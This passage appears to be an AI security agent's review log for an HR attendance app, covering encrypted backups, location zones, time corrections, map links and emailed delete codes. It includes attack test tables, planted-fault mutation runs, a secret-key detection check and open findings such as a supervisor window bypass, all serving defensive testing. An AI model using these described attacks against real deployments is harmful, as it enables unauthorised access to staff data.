     - use `npm ci --omit=dev --ignore-scripts`;
     - say to set `PGHOST`, `PGPORT`, `PGUSER=postgres…` and `PGDATABASE` from the new project's session pooler; today restore falls back to localhost;
     - fix the missing blank line before "### Extra copy", and the doubled `---`.
   - **Monthly owner routine:** check that Releases has a new `daily-` entry, and download the `monthly-` `.bin` to an offline folder.
   - **Key passphrase:** generated by the password manager, at least 16 characters. Keep recovery codes for both GitHub accounts offline.
   - **Bump rule for the developer:** review `git diff <old>..<new> -- scripts/backup package.json package-lock.json` before each `CODE_REF` bump.
7. **Settled:** the backup repo is in the HR account. Docs must keep saying "the HR GitHub account" without naming it.
8. **`.gitignore`:** add the private-key file name keygen writes (routed by the master; CI-01e).

### Pending
- The template copy in the private repo, and its settings, can't be checked from here. The owner should confirm:
  - **Settings → Actions → General → Workflow permissions** is "Read repository contents" (the workflow then raises it to `contents: write` itself);
  - there are no collaborators;
  - 2FA is on.
- `scripts/backup/backup-public-key.pem` hasn't landed (keygen not run yet), so export fails until it does.
- `npm audit signatures` was not run.

## Order S-09 (2026-12-15): routed S-08 fixes checked, and the supply-chain check

### Verdicts
- **Template (D-08 and the master's store step landed): sound.** CI-14 passes on it with no exceptions.
  - The install runs in its own step with no secret: `npm ci --omit=dev --ignore-scripts`.
  - A same-day re-run replaces the day's file with `upload --clobber`, on `daily-` only.
  - The monthly release comes from the first successful run of the month and is never replaced.
  - A failed `gh release view` other than "not found" makes the following create fail loudly (`set -e`), which is the safe outcome.
  - Small accepted risk: `--clobber` deletes the old asset before uploading, so a failed upload on a re-run loses that one day's file. Earlier days are untouched.
- **README Backups (D-08 landed): sound.** It covers the key pair before the workflow, a passphrase generated by the password manager (16+ characters), the private key in the user folder, the restore's PG* lines, `npm ci --omit=dev --ignore-scripts`, and a monthly offline copy. Nits for DevOps, none blocking:
  - setup step 5 should say the `CODE_REF` commit must include the committed public key;
  - "How it runs" should say the developer reviews `git diff <old>..<new> -- scripts/backup package.json package-lock.json` before moving the pin;
  - restore step 4's `--key private.pem` should name the real file, `ippe-backup-private-key.pem`.
- **Restore confirmation (B-07, half landed): the design is sound.** `lib.mjs` now has `summarize()` and `restoreFile()`:
  - they show the backup date, the row counts and the HR emails;
  - control and format characters print as `\uXXXX`, so a planted file can't redraw the summary with terminal escapes;
  - `open()`, which connects, is called only after the answer is exactly `yes`.

  `restore.mjs` doesn't call `restoreFile` yet, and `versionText` still records `GITHUB_SHA`. CI-15c (todo) checks both.
- **keygen and `.gitignore`:** done. keygen writes `ippe-backup-private-key.pem` to the home folder, `.gitignore` names it, and `MIN_PASSPHRASE = 16` in `seal.mjs`. CI-01e is now a real check and passes.
- **Supply chain:**
  - `npm audit signatures` in the workspace: **2 of 2 packages have verified registry signatures**, none invalid or missing. **1 has a verified provenance attestation**: `@electric-sql/pglite@0.6.3` (dev only, SLSA v1).
  - `postgres@3.4.11` is signed but has **no provenance**. That is expected for a single maintainer publishing by hand, and it stays accepted under the exact pin and sha512.
  - `npm audit --omit=dev`: **0 vulnerabilities**.

### Test changes
- **CI-14:**
  - `gh release view` is allowed;
  - `gh release upload` and `--clobber` are allowed only on `daily-` tags (literal, or a variable guarded by `=~ ^daily-`);
  - shell redirections (`>/dev/null`, `2>&1`) are no longer read as asset files;
  - the install rule is now part of CI-14 itself, so the CI-14c todo is gone.
- **CI-14b:** the reference job now has the view, upload and create store logic. 4 new mutations bring it to **42**: clobber on a `monthly-` release, upload of a `.csv`, upload of an extra file, and upload to another tag.
- **CI-01e:** a real check; `.gitignore` must name keygen's private-key file.
- **CI-15c (new, todo, pending B-07):** `restore.mjs` goes only through `restoreFile`, the `yes` check comes before `open()`, and `seal.mjs` records `CODE_REF`. Flip it to a real check when B-07 lands.
- **Stale mentions:**
  - THREAT_MODEL 5.14 (the PC backup, `pg_dump`, `pg_restore`, `restore.sql`) is cut to a retirement note; T-54 is kept, now at 365 days;
  - T-19 now points at 5.17;
  - the db.attack B-test comment now cites T-64.

  The psql lines for the db-deploy workflow (CI-07, CI-07b, G-15, G-16, T-37, T-43) are real and were left alone.

### Pending
- **B-07:** wire `restore.mjs` to `restoreFile`, and use `CODE_REF` in `versionText`. Then flip CI-15c to a real check.
- **The 3 README nits above** (DevOps).
- `scripts/backup/backup-public-key.pem` doesn't exist until the owner runs keygen.
- **Owner's settings in the private repo** (can't be checked from here): no collaborators, 2FA on both accounts.

## Order S-10 (2026-12-15): B-07 checked
- **B-07: sound.**
  - `restore.mjs` decrypts and checks the file, then calls `restoreFile`. The database password prompt and the connection sit inside `open()`, which runs only after an exact `yes`.
  - `versionText` records `CODE_REF`.
- **CI-15c is now a real check:**
  - `restore.mjs` never calls `runRestore` itself;
  - every `connect`, `connectUrl` or `postgres(` line in `restore.mjs` sits in `open:`;
  - `lib.mjs` checks `yes` before `open()`;
  - `seal.mjs` reads `CODE_REF`.

  Spot-checked: a connect added before the summary, or a direct `runRestore`, is caught.
- `node --test security/`: exit 0, 84 tests, 84 pass, 0 todo.

## Order S-11 (2026-12-15): release-2 backup fixes
### Verdicts
- **CI-15 `seal.mjs: holds a private key`: false positive, fixed in my check.**
  - B-08's `opensKey` holds the string `'-----BEGIN ENCRYPTED PRIVATE KEY-----'` so it can refuse an unencrypted key. That names the header but is not a key.
  - CI-15 now uses CI-01's whole-key pattern: header, base64 body, footer. The mutation now plants a whole key.
  - A new assertion in CI-15b shows that code naming only the header passes.
- **D-10 prune: correct, and the bug it fixes was critical.**
  - Releases are now aged by the date in the tag (`${tag#daily-}` against a 30-day cutoff, `${tag#monthly-}` against a 365-day cutoff).
  - Only exact `^daily-YYYY-MM-DD$` and `^monthly-YYYY-MM$` tags can be deleted.
  - This run's `daily-$date` and `monthly-$month` are skipped.
  - The template no longer mentions `created_at`.
  - The old CI-14 missed this because it checked which tags could be deleted, not when. CI-14 now also checks when.
- **B-08 `keygen --check`: sound.** It reads the key file and nothing else, asks for the passphrase without echo, and prints only fixed text: `OK: …` or `NO: …`. A missing or unreadable file names the path and an error code, never the passphrase. It exits 0 or 1. An unencrypted key gets NO, and so does a damaged one: `opensKey` checks p·q = n and the CRT values, because OpenSSL loads a damaged key without complaint.
- **B-09: sound, with two small route items.**
  - The snapshot check before commit catches a silent reconnect.
  - The column check before each COPY uses table names from the fixed `TABLES` list only, so nothing untrusted reaches SQL.
  - The summary shows the code commit, escaped.
  - keygen now compares realpaths, so a junction or link can't lead into the synced repo.
  - The COPY-refusal fix patches `query.reject`, an internal of postgres.js 3.4.11. That is fine under the exact pin, and `tests/db/backup.test.js` catches an upgrade that changes it.
- **F-08: sound.** All tabs share one Supabase session in `localStorage`, so "this tab's session is gone" means the person really signed out, and the tab then wipes its rendered data with a reload. One fail-open edge is routed below.

### To route
1. **Backend (nit), `lib.mjs` `copyIn`:** add `refused.catch(() => {})` after the `Promise.race`. If the stream fails first and `query.reject` fires later, that rejection has no handler and crashes the process with Node's default trace. Nothing leaks, because the restore is already failing and the transaction rolls back, but the failure output gets messy.
2. **Backend (nit), `restore.mjs`:** `COLUMNS_DIFFER` comes out as `restore failed at <table>.csv (COLUMNS_DIFFER)`, because `failLine` drops the message. Print `e.message` for that code; it holds no host or user. The helpful hint ("use schema.sql from the commit the summary shows") is lost today.
3. **Frontend, `js/session.js` `signedOut`:** fail closed. Use `if (await hasSession().catch(() => null)) return false;`. Today a throw in `getSession` leaves this tab showing data after a sign-out. RLS still blocks any new reads.

### Threat model
- **Section 8, accepted risk:** the code GitHub account has no 2FA, by the owner's decision.
  - A takeover can push to `main`, which deploys the app and schema, and can replace secrets.
  - For the backups it is limited: `CODE_REF` pins what the job runs (T-66), and the backups sit in the HR account (T-67).
  - T-67 now says the HR account must still have 2FA.

### Test changes
- **CI-15:** whole-key pattern. **CI-15b:** the planted-key mutation is now a whole key, plus a header-only case that must pass.
- **CI-14:**
  - no `created_at` or `published_at`;
  - every `gh release delete` variable is matched only by the two exact patterns;
  - the prune must `continue` past every tag this run creates.
- **CI-14b:** the reference job now has D-10's prune. 6 new mutations bring it to **48**: aged by `created_at`, deletes this run's daily, deletes this run's monthly, no skip of own releases, a loose daily pattern, and a loose monthly pattern. I checked that each trips the intended rule.
- `node --test security/`: exit 0, 84 tests, 84 pass, 0 todo.

## Order S-12 part 1 (2026-12-16): backup_reader follows the backup's table list
- **B-02** now reads `TABLES` from `scripts/backup/lib.mjs`, parsing it because it isn't exported. `backup_reader` must have SELECT on exactly those `public.*` tables, so the schema's grant and the backup's list can't drift apart in either direction:
  - a grant the backup doesn't save fails;
  - a table the backup saves but can't read fails.

  Unchanged checks: no INSERT, UPDATE, REFERENCES, DELETE, TRUNCATE or TRIGGER, no sequence or function rights, no `private` or `auth` usage, and no CREATE anywhere. It also checks that it read at least the four core tables, so a parse failure can't pass silently.
- **B-01** now also asserts `rolbypassrls = true`, alongside NOLOGIN and no admin attributes.
- **B-03** checks that each backed-up table's full count is visible to the reader. It still requires fixture rows only in the four seeded tables; for `checkins` it relies on BYPASSRLS (B-01).
- **Current state:** B-02 fails because `schema.sql` grants `public.checkins` and `lib.mjs` `TABLES` doesn't list it yet. Backend is adding it, and this is the guard working. Run: `node --test security/` exits 1 with 84 tests: 83 pass, 1 fail (B-02).

## Order S-12 part 2 (2026-12-16): step B, zones and location
Attacked Tester's zones schema (`supabase/schema.sql`, `tests/db/zones.test.js`) with the new `Z` block in `security/db.attack.test.js`. It reuses the harness; there is no new helper.

| Test | Attack | Result |
|---|---|---|
| Z-01 | A supervisor's own team zone (say, at home) lets the supervisor check in | Refused, `out_of_zone`; their team can still use it |
| Z-02 | A supervisor edits HR's or another supervisor's zone, or picks a scope (`everyone`, `Everyone`, null, or `id: null` with a scope); reads another team's zone through `get_zones`; employees call `get_zones` or `upsert_zone` | All `forbidden`; the zones table and the audit are unchanged; other teams' zones are hidden |
| Z-03 | anon, employee, supervisor or HR reads or writes `zones` or `checkins` directly; calls `private.zones_for`, `position_ok` or `dist_m` | All 42501. Only `private.can_see` and `private.my_id` are executable by authenticated users (catalog check) |
| Z-04 | NaN, ±Infinity or negative accuracy, to `check_in` and `ping_location` | `location_unclear`. Accuracy 0 is believed: the known fake-GPS limit |
| Z-05 | A client-chosen time or date | The five check-in RPCs have exactly the signatures (position only, or none), are volatile (POST only, so no position in a URL), and stamp the server clock |
| Z-06 | A sent coordinate kept anywhere | No public or private table (rate log included), and no error message, detail or hint, holds the sent digits after in, out, poor-accuracy, not-checked-in and WFH calls |
| Z-07 | Rate limits | `check_in` and `ping_location` spend the per-user write budget of 30 a minute; it recovers after a minute |

**Proof the tests bite:** a throwaway probe (scratchpad, not in the repo) appended 13 faults to a copy of `schema.sql`, one per run. Each fault must fail exactly the intended test.
- **Z-01:** the creator's own zone applies to them.
- **Z-02:**
  - the owner check is removed;
  - `get_zones` leaks every zone;
  - the scope check is removed.
- **Z-03:**
  - a SELECT grant on zones;
  - an UPDATE grant on checkins;
  - an EXECUTE grant on `zones_for`.
- **Z-04:** `position_ok` checks only for null.
- **Z-05:**
  - a `check_out(p_at)` overload;
  - a stable `check_in`.
- **Z-06:**
  - a `pos_log` table;
  - `out_of_zone` with the latitude in `detail`.
- **Z-07:** `ping_location` without its rate check.

All 13 faults are caught. The stable `check_in` fault also breaks every test that checks in, as expected.

**Run:** `node --test security/` exits 1 with 91 tests: 90 pass, 1 fail.
- B-02 fails because `schema.sql` now grants `public.correction_requests` to `backup_reader`, but `scripts/backup/lib.mjs` `TABLES` doesn't list it.
- `zones` and `checkins` are both in `TABLES` now.
- **Route:** Backend should add `['correction_requests', 'id']` to `TABLES` (assuming the key column is `id`), or drop the grant if those rows shouldn't be backed up.

**Findings, by severity.** No High or Medium defect in the schema.
- **Medium, accepted by design (T-75):** a fake position, or an accuracy of 0, passes the zone check. Nothing in a browser can prove a position; the supervisor's mark stays the record.
- **Low, accepted by design (T-76):** auto check-out needs pings. Closing or hiding the page avoids it. The README already says so.
- **Low, not testable here (T-78):** whether Supabase's API or Postgres logs capture a sent position. Added a one-time owner check to section 6.
- **Low, accepted (T-81):** `check_in` is an inside/outside oracle, and refused calls aren't rate-limited (R-07). It reveals only where the person's own workplaces are.
- **Info, for the privacy notice:** `in_zone_id`, `last_inside_at` and `first_out_at` are location-derived. `get_checkins` hides them from everyone, but the backups hold them for up to 365 days.

**THREAT_MODEL.md:**
- section 5.18: what is sent, what is kept, what the client decides, and T-75 to T-82;
- the staff privacy notice, worded for the owner to hand out;
- a log check in section 6;
- one line in section 8.

## Order S-13 (2026-12-16): slice D, "fix my times"
The new `K` block in `security/db.attack.test.js` covers what Tester's `tests/db/corrections.test.js` doesn't:

| Test | Attack | Result |
|---|---|---|
| K-01 | Extra keys in the request (`employee_id`, `status`, `decided_by`, `decided_at`, `new_time`, `id`, `created_at`) | The request stays the caller's and pending, with the time taken only from `time` |
| K-02 | A day 32 or more days back, tomorrow, a minute ahead, other fields (column names, case, trailing space, quote), a 301-character reason. Plus T-04: 18 sample characters across every refused range, in the reason, the save_day note and the zone name | All `invalid_input`; nothing stored. Day 31 and non-Latin text are allowed |
| K-03 | Deciding your own request (supervisor or HR), outside your team, as an employee, twice | `forbidden` or `already_decided`; the database is unchanged; outsiders never see `already_decided` |
| K-04 | An approval that breaks the order, per field, by HR and by a supervisor | Nothing changes in checkins, attendance, the audit or the requests |
| K-05 | Rate budgets | `request_correction` and `decide_correction` use the write budget, `get_corrections` the read budget |
| K-06 | Direct access by anon, employee, supervisor and HR, one column per update; anon calling the RPCs or `correction_json` | All 42501 |
| K-07 | What `get_corrections` shows each of 8 people | Visibility follows `can_see`; the exact key set; no email |
| K-08 | **A supervisor marks attendance past their 7-day window by approving a forgotten check-in** | **FAILS:** P is written 20 days back, a day `save_day` refuses with `date_locked` |

**Proof the tests bite.**
- I ran a throwaway probe (`kprobe.mjs` in the scratchpad) on a copy of the schema. It added a stand-in for the plain-text check and for the T-87 window fix, and with both in place all 8 K tests pass.
- It then planted 17 faults, one per run, and each failed exactly its own test:
  - **K-01:** an `employee_id` override.
  - **K-02:**
    - the window widened by one day;
    - no future check;
    - no plain-text check on the note;
    - no plain-text check on the zone name.
  - **K-03:**
    - the self-check removed;
    - `already_decided` before `forbidden`;
    - the team check removed.
  - **K-04:** the checkins constraints dropped.
  - **K-05:** each of the three rate checks removed.
  - **K-06:**
    - a SELECT grant;
    - a single-column UPDATE grant. The first run missed this one: a `WHERE` clause needs SELECT, so permission was denied anyway. Now every update sets one column, with no `WHERE`.
    - EXECUTE granted to anon.
  - **K-07:**
    - the `can_see` filter removed;
    - an email in the reply.
- K-08's fault is the live schema itself.

**Findings, by severity.**
- **Medium, OPEN (T-87, K-08):** `decide_correction` marks P on an approved weekday check-in with no check of the decider's window. A supervisor can therefore mark a team member present 8 to 31 days back, which `save_day` refuses them. It needs only the employee's request. **Fix**, choosing one: a supervisor approving a day before `today − sup_days()` writes the time but marks nothing, or the call gives `date_locked`. HR keeps 31 days.
- **Medium, accepted insider rule (T-86):** a supervisor can approve made-up times. Every approval is audited with the old and new time.
- **Low (T-90):** the reason is personal data that the supervisor and HR read. Recommend the note field's "no medical details" hint next to it.
- **Low, bounded (T-91):** request spam, at most 4 × 32 pending plus 30 a minute.
- **Info, accepted (T-93):** `decide_correction` reveals whether a request id exists.
- **Fixed during this order:** T-89, control and direction characters (K-02 green).

**THREAT_MODEL.md:** section 5.19, T-83 to T-93.

**Run:** `node --test security/` exits 1 with 99 tests: 98 pass, 1 fail (K-08, T-87). B-02 is green now that `correction_requests` is in the backup.

## Order S-14 (2026-12-16): slices F to N, and the K plan
**K plan:** `docs/specs/K-notifications.md` describes FCM web push sent by a Pages Function, `/api/push`.
- The database queues events in `private` and posts them by `pg_cron` and `pg_net`, with a push key.
- Notifications are fixed templates with no personal details on a locked screen, opt-in, and offered only on the person's own device.
- **Question 1 for the owner:** it needs two secrets (the FCM service account and the push key), not one.

### Slice F, holidays: the `HD` tests
| Test | Attack | Result |
|---|---|---|
| HD-01 | An HR since demoted changes, adds or deletes holidays; HR smuggles `created_by`, `id` or `created_at` | `forbidden`, nothing changes; the server sets who and when |
| HD-02 | A check-in at 01:30 India time, still the previous day in UTC, around a holiday | The holiday check-in marks nothing; the next day marks P (India dates) |

Tester's `holidays.test.js` covers the rest.

**Proof:** 4 planted faults, all caught:
- a supervisor allowed in `upsert_holiday`;
- `delete_holiday` open to the wrong role;
- `created_by` taken from the payload;
- `check_in` using the UTC `current_date`.

**THREAT_MODEL:** section 5.20, T-94 to T-98. No new defect; T-95 (comp-off moves when HR edits past holidays) is accepted and audited.

**Run:** `node --test security/` exits 1 with 101 tests: 99 pass, 2 fail. Both failures are other agents' unfinished work:
- **B-02:** `holidays` and `work_rules` are granted to `backup_reader` but missing from `lib.mjs` `TABLES` (Backend).
- **F-09:** a server error code, `rules_past`, has no frontend text (Frontend).
- **K-08 (T-87) now passes:** `decide_correction` no longer marks a supervisor's approval past the window. That was fixed elsewhere; re-checked here.


## Order S-15 (2026-12-22): backups move to Google Drive

**Design review:** sound. "No extra encryption" was accepted on the owner's 2-step verification, with the folder and script never shared (THREAT_MODEL 5.28, T-140).

### Re-review of c09ac63..13c1b91 (37 commits): no High, no Medium
- **Backup functions (5ce2f8a, 42d2ecb):**
  - a wrong, null, over-long or not-yet-made key is `forbidden` before anything is written;
  - the key is checked with `=` against the one stored hash;
  - only right-key calls count, 1000 an hour;
  - `backup_page` serves only `private.backup_tables()`, with names through `%I`, the key column's type taken from the catalog, and `p_after` as a parameter;
  - `new_backup_key` refuses a signed-in session, and nothing in `private` is callable by clients.

  The catalog sweep shows anon can call only `ping`, `backup_page` and `backup_done`, with no direct table access beyond SELECT on profiles and status_codes. tests/db/drive_backup.test.js covers each case.
- **restore.mjs (13c1b91):**
  - the manifest must name exactly `TABLES`, and the working copy also requires the same keys;
  - all SQL names come from `TABLES`, and every value is a parameter;
  - each row must have exactly this database's columns, and `user_id` is cleared;
  - it asks yes before it connects, and the URL comes from a hidden prompt and is never stored or printed;
  - `backup_reader` is NOLOGIN with no password.
- **Drive script (d1c2f12, 3a8edbc, 5eca431):** CI-14 passes on the committed script, and CI-14b now passes.
- **The rest:**
  - **d5f6679:** `save_day` refuses everyone's own row, which closes this audit's Medium.
  - **8a0a551:** `get_job_health` is HR only, rate-limited, and returns no job command or return message.
  - **5359477, 37bbc95:** `night_close` creates no overtime for daytime rows.
  - **b9575c4:** `export_all` is still HR only and audited, now with the year.
  - **8e2c09f, 37edb3c, e6c4658:** each is a narrowing check.
  - **03b2e28, 1b63250:** CI fails closed.
  - **9414ea3:** every preload is pinned and already allowed by the CSP.
  - **Frontend:** no new DOM sink, and `_headers` is unchanged.
- **Low, carried:**
  - T-23: the preloads carry no SRI;
  - `backup_reader` keeps its select grants (harmless while NOLOGIN; revoke them when convenient);
  - T-141's child-first order is in the working copy of lib.mjs, not yet committed.

**Run:** `node --test security` gives 112 tests: 110 pass, 0 fail, 2 skipped (CI-10: another session's server holds port 5199).

### Follow-up (236cb9b, 198ed57, 9234d23, 5eca431): clear
- **236cb9b (T-141):** the manifest is read child-first and the restore loads parents first. The restore refuses a manifest whose tables or keys differ from `TABLES`, and builds its own manifest from `TABLES`.
- **198ed57 (T-144):** `backup_reader` is never created. Where it exists, each schema run leaves it with no login, no password and no grants; only BYPASSRLS stays, which does nothing alone.
- **9234d23:** runs the real script in a vm with a fake host and fake Drive, with no network. A wrong key writes nothing.
- **5eca431:** passes CI-14b.
- **B-01 to B-03 (security/db.attack.test.js)** are retargeted:
  - B-01: a new database has no such role, and no non-platform role can log in or bypass RLS;
  - B-02: after an upgrade from live's grants, the role has no login, no password, no grant of its own and no membership;
  - B-03: acting as the role, every table, RPC, private and auth read is denied.

### Test changes (security/ci.attack.test.js)
- **CI-14 (new):** the Drive script and manifest. CI-14a is its self-check with 21 mutations.
- **CI-14b:** `urlFetchWhitelist` is the Supabase host only. This is now a real test (5eca431).
- **CI-15, CI-15b and CI-15c (new):** the restore.
  - It never logs the URL or data, needs TLS, and writes no file.
  - SQL is built only from `TABLES`, the manifest must match `TABLES`, and `user_id` is cleared.
  - It asks yes before it connects, and the URL comes from `askHidden`.
  - CI-15b has 17 mutations.
- **CI-01e:** no key file of any kind is in the repo; the public-key pin is gone with 13c1b91.
- **CI-02c:** no repository secret anywhere in the README, and the key goes only to Script Properties.
- **CI-02d:** reworded only.

## Order S-16 (2026-12-28): Spec N, check-in positions and Google Maps links

**Verdict:** no High, no Medium. One Low is open (T-150). THREAT_MODEL 5.29 holds T-146 to T-153.

### Review of 39fb341 (frontend): clear
- **The address is built from numbers only.** `mapsUrl` returns the one `https://www.google.com/maps/search/?api=1&query=<lat>,<lng>` form only when both values pass `Number.isFinite` and lie on the globe, and `''` otherwise. Strings, objects, BigInt, NaN, Infinity and injection text all give `''` (FM-01, with a 5,000-value fuzz).
- **Pasted text is never fetched or opened.** `parseMapsText` uses patterns and `URL` only. With every network and window call trapped, no input reaches one, and neither `js/geo.js` nor `js/zones.js` holds one. Short links fill in nothing, and only `String(got.lat)` and `String(got.lng)` reach the form (FM-02).
- **The link** is made by `mapsLink` alone: `href` only from `mapsUrl`, `target="_blank"`, `rel="noopener noreferrer"` and `textContent`. It is the only new-tab link in js/** and index.html. A value that is not a usable number makes no element at all (FM-03).
- **Nothing lets HTML in.** There is no new sink (F-04), and the name in the link's label is set with `setAttribute`.
- **Low, open: T-150.** The plain-numbers pattern backtracks on long runs of spaces (30,000 spaces take about 1.5 s), and `#zone-paste` has no `maxlength`. Only the HR person who pastes is slowed. Fix: add a `maxlength`, or tighten the pattern. FM-04 is its todo.
- **Info.** The host check also accepts look-alike hosts such as `google.evil.com`. This is harmless, because nothing is fetched and only the numbers are used. A tiny value shows as `1e-7` in the address; this is cosmetic.

### Review of debf9ee (backend): no finding
- **Reading.** The position is HR's only: every check-in reply drops `position_keys()` and adds `position_json()`, which is `{}` for any role but `hr`. This covers `check_in`, `check_out`, `ping_location`, `get_checkins` and `get_history`, plus the overtime and holiday-work rows. Corrections, the audit and `export_all` carry none, and table grants are unchanged.
- **Retention.** `night_close` erases positions over `position_days()` (90) and keeps the times.
- **Storage.** Only `check_in` writes the columns, and a check constraint requires all three values or none.

### Tests
- **NP-01 to NP-05** (db.attack). They turn themselves on when the columns exist. On debf9ee all five pass, and they catch six planted faults: a supervisor gate, a copy into another table, an 88-day erase, an erase undone, a later position stored, and a new reader of the columns.
- **Z-06** now allows the position only in `checkins`' three columns.
- **FM-01 to FM-03** pass, and FM-04 is a todo. They catch five planted faults: no range check, `rel` without noreferrer, a fetch of the paste, the raw paste copied into the form, and an `href` taken from the value.
- **S-06** (save_day mass assignment) failed on Mondays, because yesterday is a Sunday and save_day rightly answers `off_day`. It now uses the last working day.

### Follow-up (2026-12-28): bef9003, 5105226, d969c54, a2f2c28, 77ccd39: clear
- **bef9003 closes T-150.** The pattern has one separator, so spaces cannot match twice. Text over `MAX_PASTE` (4000) gets a problem before any pattern runs, and `#zone-paste` has `maxlength="4000"`. FM-04 is now a real test, at the cap and beyond it, with a check that the `maxlength` matches.
- **5105226.** HR's overtime and holiday-work rows show the position through `positionBits`, so only from `mapsUrl`, with no new sink. The server sends the keys only to HR (T-146).
- **d969c54** clears the paste box on Edit, and **a2f2c28** changes only layout (a `.block` span).
- **77ccd39** (phone bar) only moves existing menu items between the bar and the More sheet. A hidden section stays hidden, the server still gates every section (RG-02), and there is no HTML sink or new link.
- **Date sweep of security/ (faked clock: a preload that moves Date and PGlite's clock):**
  - **Thu 31 Dec 2026, 19:00 India time:** Z-01, Z-04, Z-06 and Z-07 failed with `checkin_closed`, because staff check-in closes at 18:30.
  - **Fri 1 Jan 2027, 09:00:** all passed.
  - **Sun 3 Jan 2027, 09:00:** the same four tests and Z-05 failed with `sunday_closed`.

  All five failures came only from the test's own clock; no app bug was found. The Z block now runs on a Wednesday at 10:00 India time, with the clock moving on from there. After the fix, all 121 pass at the real time and at all three dates. S-06 was fixed earlier, in 9123650.

## Order S-17 (2026-12-28): Spec O, map in the app, supervisors' positions, zone delete by emailed code, pg_net fast path

**Verdict: clear to ship. No High or Medium finding.**
- **T-160** (the per-person daily cap, Low) was closed in e3cf195; see the follow-up below.
- **Two live checks for the owner:** T-168, and the web app URL kept private (T-164).
- **The pg_net hook** was reviewed in the working copy, then landed as 5b37eb2. O, OH, NP and A-01 were run again on that commit: 20 pass, 1 todo (O-05).

### Backend: 57f9606 (spec), 4ebbfdc (contract), d5dc108 (O7), a4ea000 (zone delete), 5b37eb2 (pg_net hook): no finding
- **O7.** `position_json` gives positions to HR, or to the subject's current supervisor when that is not the viewer. Every reader goes through it (O-09, O-10, NP-01, NP-05).
  - **Info:** when someone changes team, the new supervisor sees that person's last 90 days of positions (T-157).
- **Zone delete.** `zone_delete_finish` checks in this order: role, write budget, the edit rule, the format (no try used), then the live code for this person and this zone.
  - A wrong code is **returned**, so the try is saved (T-161, the contract change in 4ebbfdc). The 5th wrong try ends the code.
  - The right code ends it and soft-deletes the zone. The audit row has neither the code nor the address.
  - The code comes from `gen_random_uuid()` bytes, kept as a salted sha256.
  - `<>` on the hash is not constant-time. That doesn't matter here: tries are capped, and network jitter dwarfs the timing.
  - `night_close` erases codes after an hour, and the outbox and day counters once they expire.
- **mail_take.** The key is checked first, and it has its own budget of 120 an hour. In one statement it deletes everything queued and returns only the live rows, with `to`, `subject` and `body` (O-06, O-07).
- **The hook (5b37eb2).**
  - `private.mail_url_ok` is anchored, and the table's CHECK enforces it too.
  - `set_mail_url` refuses any signed-in caller. `null` clears the URL.
  - The post carries `{}`, sends only after commit, and its errors are swallowed, so the minute trigger is the fallback.
  - The grants block revokes `net` from PUBLIC, anon and authenticated, and stops if `postgres` itself would lose `http_post`.
  - OH-01 to OH-04 pass. They catch 8 faults planted in the real code: a loose anchor, `.*` in the pattern, a select grant on `mail_hook`, an execute grant on `set_mail_url`, the address in the body, the code in the URL, a revoke without PUBLIC, and no table revoke.
- **Low, closed in e3cf195: T-160.** When reviewed there was no per-person daily cap. One person (or a stolen session) can use the app's 80 emails a day in 16 hours. O-05 stays todo; I propose 10 a day per person.

### Frontend: 5e5f2d6, 7bae2e3, 1143522, 3e68a09, 017939f, 5f1af83: clear
- **CSP.** The only addition is `https://tile.openstreetmap.org`, in `img-src` (OM-01). The tiles send only the origin as referrer; the page keeps `no-referrer`.
- **Leaflet.**
  - It is vendored, never in `index.html`, and loaded only by `map-loader.js` from 'self'.
  - **Origin checked:** `leaflet.js` and `leaflet.css` hash to the SRI values Leaflet publishes for 1.9.4 (`sha256-20nQ…ZBo=` and `sha256-p4Nx…BMY=`). OM-02 now pins both, so the pin does not rest on our copy.
  - The PNGs and LICENSE are inert under the CSP; VL-01 pins them.
- **XSS.** Names reach Leaflet only as `el('span', {}, name)` nodes. The marker `title` is an attribute, and the attribution is a fixed literal (OM-03).
- **Delete screens.**
  - The code box is `inputmode=numeric`, `maxlength=6`, `autocomplete=one-time-code`.
  - The code is never stored or logged, and junk is refused before any call.
  - `tries_left` is shown from the server's reply. A deletion counts only on `{id, deleted_at}` (5f1af83).

### Devops: 6a6652d, cb06ae3, 94f4f5a, 3df3c0a, f9fd7ca: clear
- **The deploy** adds `vendor/` only (CI-02b), and `/vendor/*` is cached for a year. That is safe because the folder name carries the version.
- **The script.**
  - Four scopes, the new one `script.send_mail` (MailApp: send only, no reading).
  - Log lines are plain literals. MailApp gets exactly `mail_take`'s fields.
  - `doPost` takes no request and answers `ok`, and there is no `doGet` (CI-14).
  - **T-166 decision:** keeping the URL private was not enough on its own. f9fd7ca adds a 60-second CacheService guard before any fetch, so posts and the trigger together stay within the 120-an-hour budget, and a flood spends no UrlFetch (CI-14d).
- **README** (3df3c0a): deploy as Me / Anyone, and tells the owner not to share the URL. The URL is never committed (CI-01) and never named by the browser (CI-14c).

### Tester: dbca6de, e3af297, 81b4d1a: clear
- These change tests only. The e2e test drives the real `sendCodes()` with a fake MailApp, and the backup round trip keeps `deleted_at` and `deleted_by`.
- Neither puts a real URL, key or address in the repo (CI-01 passes).

### Tests added (2e02e34 and this order)
- **O-01 to O-11:** codes, tries, caps, mail_take, privacy, O7. They caught 18 of 19 faults planted in a stand-in, and the one miss is now its own case.
- **OH-01 to OH-04:** the hook, the SSRF pattern, and `net`'s grants against Supabase-style grants made *before* schema.sql.
- **Updated:** NP-01, NP-05 and A-01 follow O7 and `mail_take`. CI-02b and CI-14 cover the new script. OM-02 is pinned.

### For the owner at release (THREAT_MODEL 6)
- After pasting `schema.sql`, look for `WARNING: net: … can still reach schema net`. On live, `net` belongs to Supabase's admin role, so a revoke run as `postgres` may not take back that role's grants.
- Settings → API → Exposed schemas must list neither `net` nor `extensions`.
- Keep the web app URL out of chats and documents.

### Follow-up (2026-12-28): e3cf195 closes T-160
- **Clear.** `zone_delete_start` refuses a person's 11th code of the India day with `rate_limited`. It counts `private.zone_codes` from the start of the India day; `mail_take` and code replacement never delete those rows, and `night_close` now keeps them for the whole day.
- **O-05 is a real test now.** It checks:
  - 10 codes, then `rate_limited` hours later and at 23:50 India time;
  - other people are unaffected;
  - the count starts again at 00:10 the next day.
  It catches three faults planted in the real code: a cap of 100, counting the outbox, and an hourly window.
- **O-04** now has 8 people × 10 codes reach the app's 80, after which a 9th person gets `mail_cap`.
- **99aadc1 and 899ecd5** change tests only. The made-up web app URL in 899ecd5 passes CI-01.

### Release check (2026-12-28): Spec O live in 852535e (= 3e1b4dd but docs/orders and .claude), pushed 17:11 IST, live 17:15
Taken from the master's live checks. I did not reach live myself (no live changes).
- **Schema.** The owner pasted it at about 16:55. The live fingerprint matches expected-O.txt in all 10 sections.
- **T-168.**
  - **Grants:** anon and authenticated keep `net` usage and `http_post` execute, as recorded.
